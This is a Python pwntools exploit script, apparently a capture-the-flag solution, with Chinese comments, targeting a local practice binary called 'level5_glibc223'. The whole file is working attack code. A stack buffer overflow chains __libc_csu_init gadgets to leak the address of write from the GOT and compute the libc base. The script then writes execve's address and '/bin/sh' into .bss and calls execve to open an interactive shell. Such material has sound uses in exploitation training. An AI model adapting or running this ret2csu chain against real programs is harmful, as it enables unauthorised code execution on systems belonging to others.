from pwn import *

context.arch = 'amd64'

elf = ELF('./level5_glibc223', checksec=False)
libc = ELF('./libc-2.23.so', checksec=False)

write_got = elf.got['write']
read_got = elf.got['read']
main_addr = elf.symbols['main']
bss_base = elf.bss()

csu_end = 0x40061a
csu_front = 0x400600


def csu(rbx, rbp, r12, r13, r14, r15, last):
    """调用 __libc_csu_init 中的 gadget。

    r12 = 函数指针所在的地址
    r13 -> rdx
    r14 -> rsi
    r15 -> edi
    rbx = 0, rbp = 1 让循环只执行一次
    """
    payload = b'a' * 0x80 + b'b' * 8
    payload += p64(csu_end)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front)
    payload += b'a' * 0x38
    payload += p64(last)

    p.send(payload)
    sleep(0.5)


p = process('./level5_glibc223')

# write(1, write_got, 8)
p.recvuntil(b'Hello, World\n')
csu(0, 1, write_got, 8, write_got, 1, main_addr)

write_addr = u64(p.recvn(8))
libc_base = write_addr - libc.symbols['write']
execve_addr = libc_base + libc.symbols['execve']

log.info("write     = %s" % hex(write_addr))
log.info("libc_base = %s" % hex(libc_base))
log.info("execve    = %s" % hex(execve_addr))

# read(0, bss_base, 16)，写入 execve 地址和 "/bin/sh"
p.recvuntil(b'Hello, World\n')
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
p.send(p64(execve_addr) + b'/bin/sh\x00')

# execve(bss_base + 8, 0, 0)
p.recvuntil(b'Hello, World\n')
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)

p.interactive()
